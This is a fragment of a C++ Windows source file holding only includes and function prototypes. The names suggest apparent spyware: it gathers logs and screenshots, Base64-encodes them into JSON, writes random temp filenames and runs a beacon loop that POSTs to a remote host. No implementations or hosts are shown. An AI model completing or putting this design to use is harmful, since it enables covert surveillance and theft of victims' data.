#include <windows.h>
#include <iostream>
#include <fstream>
#include <filesystem>
#include <fileapi.h>
#include <cstdlib>
#include <ctime>
#include <string>
#include <iterator>
#include <chrono>
#include <random>
#include <thread>
#include <vector>
#include <sstream>
#include <json.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <screencap.h>
#include <utils.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "Crypt32.lib")

std::string createJsonPayload(std::string logPath, std::string ssPath);
std::vector<BYTE> getRawBytes(const std::string& filePath);
std::string Base64Encode(const std::vector<BYTE>& rawBytes);
std::wstring genRandomFilename(size_t length = 12, const std::wstring& ext = L".tmp");
bool SendJsonPost(const std::wstring& host, INTERNET_PORT port, const std::wstring& endpoint, const std::string& j, bool useHttps = true);

void beaconLoop(std::string logPath);